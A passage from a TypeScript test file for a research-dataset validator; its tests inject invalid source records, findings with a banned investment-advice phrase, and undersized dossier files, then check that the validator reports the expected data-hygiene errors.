      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) unreferenced + (b) banned P11.01 companyfacts URL + (c) synthetic JSON-metadata SHA + bare-root URL
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://once.com/?test=1',
        source_kind: 'lab_blog',
        title: 'Synthetic Bare-Root Unreferenced P10.06 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1006-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1006-banned-companyfacts',
        canonical_url: 'https://data.sec.gov/api/xbrl/companyfacts/CIK0000796343.json',
        source_kind: 'sec_filing',
        title: 'Banned P11.01 Companyfacts Endpoint Test',
        authors_or_org: 'SEC',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: 'c'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (d) cross-phase bleed + (e) missing mechanism link & short counter_evidence_and_limits + (f) banned advice phrase
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1006Find = findings.find((r) => r.step_id === 'P10.06')
      if (p1006Find && Array.isArray(p1006Find.source_ids)) {
        p1006Find.source_ids = [...p1006Find.source_ids, 'src-p1003-sec-adobe']
        p1006Find.linked_mechanism_ids = ['mech-digital-ownership-erosion-sovereign-software-backlash']
        p1006Find.counter_evidence_and_limits = 'Too short counter note.'
        p1006Find.headline_claim = `${String(p1006Find.headline_claim ?? '')} strong buy price target`
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      // (g) missing anchor "Broadcom", local file:// URI & under-6,000B dossier
      writeFileSync(
        join(tmp, 'content/software/monetization-and-subscription-transitions.md'),
        '# Short\n\nIBM Creative Cloud Office 365 Autodesk Unity Counter-Evidence Falsification file:///Users/test/a.md\n',
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bx zero-unreferenced src-p1006-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx P11.01 companyfacts reservation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx Finding #106 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx Finding #106 mechanism link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx Finding #106 depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx Finding #106 non-investment-advice violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx dossier size violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4bx dossier anchor violation') && e.message.includes('Broadcom')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bx dossier portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4p digital_ownership_consumer_law and Pass 4by reject unreferenced source, EUR-Lex/companyfacts URLs, synthetic SHA, bare-root URL, cross-phase bleed, modality leak, missing links, advice phrase, and dossier violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4by-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) unreferenced + (b) banned EUR-Lex WAF-202 & P11.01 companyfacts URLs + (c) synthetic JSON SHA + bare-root URL
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://www.stopkillinggames.com/?test=1',
        source_kind: 'policy_doc',
        title: 'Synthetic Bare-Root Unreferenced P10.07 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1007-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1007-banned-eurlex',
        canonical_url: 'https://eur-lex.europa.eu/legal-content/EN/TXT/?uri=CELEX:32019L0770',
        source_kind: 'policy_doc',
        title: 'Banned EUR-Lex WAF-202 Test Source',
        authors_or_org: 'EUR-Lex',
        published_at: '2019-05-20',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC-BY-4.0',
        storage_mode: 'metadata_only',
        content_sha256: 'd'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1007-banned-companyfacts',
        canonical_url: 'https://data.sec.gov/api/xbrl/companyfacts/CIK0000796343.json',
        source_kind: 'policy_doc',
        title: 'Banned P11.01 Companyfacts Endpoint Test',
        authors_or_org: 'SEC',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: 'e'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (d) cross-phase bleed + (e) wrong content_modality leaking into v_copyright_litigation_timeline
      const events = readJsonl('data/macro/policy-social-events.jsonl')
      const p1007Ev = events.find((r) => r.category === 'digital_ownership_consumer_law')
      if (p1007Ev) {
        p1007Ev.source_id = 'src-p1005-valve-ssa'
        p1007Ev.content_modality = 'code'
        p1007Ev.friction_domain = 'not_applicable'
      }
      writeJsonl('data/macro/policy-social-events.jsonl', events)

      // (f) Finding #107 cross-phase bleed, missing mechanism/blocker link, short counter, banned advice phrase
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1007Find = findings.find((r) => r.step_id === 'P10.07')
      if (p1007Find && Array.isArray(p1007Find.source_ids)) {
        p1007Find.source_ids = [...p1007Find.source_ids, 'src-p1005-valve-ssa']
        p1007Find.linked_mechanism_ids = []
        p1007Find.linked_blocker_ids = []
        p1007Find.counter_evidence_and_limits = 'Too short counter.'
        p1007Find.headline_claim = `${String(p1007Find.headline_claim ?? '')} strong buy price target`
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      // (g) missing anchor "2019/770", local file:// URI & under-6,000B dossier
      writeFileSync(
        join(tmp, 'content/software/digital-ownership-revocation-and-law.md'),
        '# Short\n\nSteam Xbox PlayStation Ubisoft Adobe Stop Killing Games AB 2426 Counter-Evidence Falsification file:///Users/test/a.md\n',
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4by zero-unreferenced src-p1007-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by EUR-Lex WAF-202 ban violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by P11.01 companyfacts reservation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4by zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by policy event isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by modality isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'digital_ownership_consumer_law events must set content_modality to "infrastructure_non_ip"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'digital_ownership_consumer_law events require friction_domain "digital_ownership_eula_revocation"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by Finding #107 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by Finding #107 mechanism link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by Finding #107 blocker link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by Finding #107 depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by Finding #107 non-investment-advice violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4by dossier size violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4by dossier anchor violation') && e.message.includes('2019/770')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4by dossier portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bz rejects unreferenced source, companyfacts URL, live gitclear.com URL, synthetic SHA, bare-root URL, cross-phase bleed, missing mechanism/blocker links, advice phrase, and dossier violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bz-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) unreferenced + (b) banned P11.01 companyfacts + (c) live non-Wayback gitclear.com + (d) synthetic JSON SHA & bare-root URL
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://example.org/?test=p1008',
        source_kind: 'policy_doc',
        title: 'Synthetic Bare-Root Unreferenced P10.08 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1008-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1008-banned-companyfacts',
        canonical_url: 'https://data.sec.gov/api/xbrl/companyfacts/CIK0000796343.json',
        source_kind: 'policy_doc',
        title: 'Banned P11.01 Companyfacts Endpoint Test',
        authors_or_org: 'SEC',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: 'e'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1008-banned-live-gitclear',
        canonical_url: 'https://www.gitclear.com/ai_assistant_code_quality_2025_research',
        source_kind: 'dataset',
        title: 'Banned Live GitClear URL Outside Wayback',
        authors_or_org: 'GitClear',
        published_at: '2025-01-28',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'LicenseRef-GitClear-Archive',
        storage_mode: 'metadata_only',
        content_sha256: '1'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (e) cross-phase bleed (src-p1002-*) + (f) missing mechanism/blocker links, short counter & banned advice phrase
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1008Find = findings.find((r) => r.step_id === 'P10.08')
      if (p1008Find && Array.isArray(p1008Find.source_ids)) {
        p1008Find.source_ids = [...p1008Find.source_ids, 'src-p1002-npm-replicate']
        p1008Find.linked_mechanism_ids = []
        p1008Find.linked_blocker_ids = []
        p1008Find.counter_evidence_and_limits = 'Too short counter.'
        p1008Find.headline_claim = `${String(p1008Find.headline_claim ?? '')} strong buy price target`
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      // (g) missing anchor "GitClear", local file:// URI & under-6,000B dossier
      writeFileSync(
        join(tmp, 'content/software/release-cycle-compression-1969-2026.md'),
        '# Short\n\nWaterfall Agile Continuous Delivery DORA METR Vibe Counter-Evidence Falsification file:///Users/test/a.md\n',
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bz zero-unreferenced src-p1008-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz P11.01 companyfacts reservation violation'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bz live gitclear.com Cloudflare-403 ban violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz Finding #108 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz Finding #108 mechanism link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz Finding #108 blocker link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz Finding #108 depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz Finding #108 non-investment-advice violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz dossier size violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4bz dossier anchor violation') && e.message.includes('GitClear')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bz dossier portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4ca enforces Ring 2C P10.09 survival methodology isolation, OpenAlex URL lock, SHA hygiene, anchors & non-investment-advice', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4ca-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content/software'), join(tmp, 'content/software'), { recursive: true })

      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .map((l) => l.trim())
          .filter(Boolean)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://example.org/',
        source_kind: 'paper',
        title: 'Synthetic Bare-Root Unreferenced P1009 Source',
        authors_or_org: 'Test Author',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1009-oa-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1009-oa-banned-companyfacts',
        canonical_url: 'https://data.sec.gov/api/xbrl/companyfacts/CIK0000796343.json',
        source_kind: 'paper',
        title: 'Banned P11.01 Companyfacts Endpoint Test',
        authors_or_org: 'SEC',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: 'e'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1009Find = findings.find((r) => r.step_id === 'P10.09')
      if (p1009Find && Array.isArray(p1009Find.source_ids)) {
        p1009Find.source_ids = [...p1009Find.source_ids, 'src-p1008-oa-parnas-1972-modules']
        p1009Find.linked_mechanism_ids = []
        p1009Find.linked_blocker_ids = []
        p1009Find.counter_evidence_and_limits = 'Too short counter.'
        p1009Find.headline_claim = `${String(p1009Find.headline_claim ?? '')} strong buy price target`
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      writeFileSync(
        join(tmp, 'content/software/software-survival-and-ownership-regimes.md'),
        '# Short\n\nKaplan-Meier Aalen-Johansen Cox Left-Truncation Ratchet Counter-Evidence Falsification P10.10 file:///Users/test/a.md\n',
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4ca zero-unreferenced src-p1009-oa-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca P11.01 companyfacts reservation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca OpenAlex URL lock violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca Finding #109 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca Finding #109 mechanism link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca Finding #109 blocker link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca Finding #109 depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca Finding #109 non-investment-advice violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca dossier size violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4ca dossier anchor violation') && e.message.includes('Mantel-Byar')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ca dossier portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4cb enforces Ring 2C P10.10 capstone synthesis isolation, OpenAlex URL lock, SHA hygiene, anchors & non-investment-advice', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4cb-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content/software'), join(tmp, 'content/software'), { recursive: true })

      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .map((l) => l.trim())
          .filter(Boolean)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://example.org/',
        source_kind: 'paper',
        title: 'Synthetic Bare-Root Unreferenced P1010 Source',
        authors_or_org: 'Test Author',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1010-oa-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1010-oa-banned-companyfacts',
        canonical_url: 'https://data.sec.gov/api/xbrl/companyfacts/CIK0000796343.json',
        source_kind: 'paper',
        title: 'Banned P11.01 Companyfacts Endpoint Test',
        authors_or_org: 'SEC',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: 'e'.repeat(64),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1010-oa-wrong-dir-digest',
        canonical_url: 'https://api.openalex.org/works/W9999999901',
        source_kind: 'paper',
        title: 'Synthetic Wrong-Dir Digest P10.10 Test Source',
        authors_or_org: 'Test Author',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'structured_digest_only',
        content_sha256: 'f'.repeat(64),
        local_path: 'content/sources/open-cards/wrong.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1010-oa-disallowed-snapshot',
        canonical_url: 'https://api.openalex.org/works/W9999999902',
        source_kind: 'paper',
        title: 'Synthetic Disallowed Snapshot P10.10 Test Source',
        authors_or_org: 'Test Author',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: '1'.repeat(64),
        local_path: 'content/sources/open-cards/p1010-oa-disallowed-snapshot.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1010Find = findings.find((r) => r.step_id === 'P10.10')
      if (p1010Find && Array.isArray(p1010Find.source_ids)) {
        p1010Find.source_ids = [...p1010Find.source_ids, 'src-p1009-oa-kaplan-meier-1958']
        p1010Find.linked_mechanism_ids = []
        p1010Find.linked_blocker_ids = []
        p1010Find.counter_evidence_and_limits = 'Too short counter.'
        p1010Find.headline_claim = `${String(p1010Find.headline_claim ?? '')} strong buy price target`
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      writeFileSync(
        join(tmp, 'content/software/historical-laws-of-software-longevity.md'),
        '# Short\n\npooledSoftwareLongevityLawScore Platform Shift Rent-Seeking Revocability Verification Counter-Example Falsification Paper XI Paper XII file:///Users/test/a.md\n',
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cb zero-unreferenced src-p1010-oa-* linkage violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cb storage_mode violation: "src-p1010-oa-unreferenced-bare-root"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cb storage_mode violation: "src-p1010-oa-wrong-dir-digest"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cb storage_mode violation: "src-p1010-oa-disallowed-snapshot"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb P11.01 companyfacts reservation violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb OpenAlex URL lock violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb Finding #110 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb Finding #110 mechanism link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb Finding #110 blocker link violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb Finding #110 depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb Finding #110 non-investment-advice violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb monograph size violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4cb monograph anchor violation') && e.message.includes('Lock-In')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cb monograph portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 10 W1: Pass 3e resolves software_product_cohort & policy_social_events FKs and rejects dangling product/pse IDs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p10w1-p3e-'))
    try {
      copyRepoToTmp(tmp)
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const origMs = readFileSync(msPath, 'utf-8').trimEnd()
      writeFileSync(
        msPath,
        `${[
          origMs,
          JSON.stringify({
            event_id: 'ms-p10w1-valid-product',
            date: '2026-03-06',
            epoch_id: 'epoch-4-rlvr-agents-computer-use',
            category: 'data_wave',
            title: 'Valid software_product_cohort FK test',
            summary: 'Verifies Pass 3e accepts canonical software_product_cohort IDs.',
            linked_entity_ids: ['valve-steam'],
            source_id: 'src-p1001-steamworks-yir-2025'
          }),
          JSON.stringify({
            event_id: 'ms-p10w1-valid-pse',
            date: '2024-09-24',
            epoch_id: 'epoch-3-omni-open-convergence',
            category: 'policy_legal',
            title: 'Valid policy_social_events FK test',
            summary: 'Verifies Pass 3e accepts canonical policy_social_events IDs.',
            linked_entity_ids: ['pse-p1007-ca-ab2426-enacted-2024'],
            source_id: 'src-p1007-ca-ab2426-statute'
          }),
          JSON.stringify({
            event_id: 'ms-p10w1-dangling-product',
            date: '2026-03-06',
            epoch_id: 'epoch-4-rlvr-agents-computer-use',
            category: 'data_wave',
            title: 'Dangling software_product_cohort FK test',
            summary: 'Verifies Pass 3e rejects dangling software product IDs.',
            linked_entity_ids: ['nonexistent-software-cohort-product'],
            source_id: 'src-p1001-steamworks-yir-2025'
          }),
          JSON.stringify({
            event_id: 'ms-p10w1-dangling-pse',
            date: '2024-09-24',
            epoch_id: 'epoch-3-omni-open-convergence',
            category: 'policy_legal',
            title: 'Dangling policy_social_events FK test',
            summary: 'Verifies Pass 3e rejects dangling policy_social_events IDs.',
            linked_entity_ids: ['pse-p1007-nonexistent-event'],
            source_id: 'src-p1007-ca-ab2426-statute'
          })
        ].join('\n')}\n`,
        'utf-8'
      )
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p10w1-valid-product') &&
            e.message.includes('valve-steam')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p10w1-valid-pse') &&
            e.message.includes('pse-p1007-ca-ab2426-enacted-2024')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p10w1-dangling-product') &&
            e.message.includes('nonexistent-software-cohort-product')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p10w1-dangling-pse') &&
            e.message.includes('pse-p1007-nonexistent-event')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 10 W1: 16 Ring 2C src-p10* milestones obey 5/5 epochs, 10/10 steps, SHA-verified sources, hygiene, zero Phase 2-9 bleed, and 10 Wave 1 orgs are referenced', () => {
    const readJsonl = (relPath: string): Record<string, unknown>[] =>
      readFileSync(join(REPO_ROOT, relPath), 'utf-8')
        .split(/\r?\n/)
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
    const readYamlIds = (relPath: string): Set<string> => {
      const rows = Bun.YAML.parse(readFileSync(join(REPO_ROOT, relPath), 'utf-8')) as { id: string }[]
      return new Set(rows.map((r) => r.id))
    }

    const milestones = readJsonl('data/observations/milestones.jsonl')
    const sources = readJsonl('data/observations/sources.jsonl')
    const sourceById = new Map(sources.map((s) => [String(s.source_id), s]))
    const p10Milestones = milestones.filter((m) => typeof m.source_id === 'string' && m.source_id.startsWith('src-p10'))

    expect(p10Milestones.length).toBe(16)
    expect(new Set(p10Milestones.map((m) => String(m.epoch_id))).size).toBe(5)

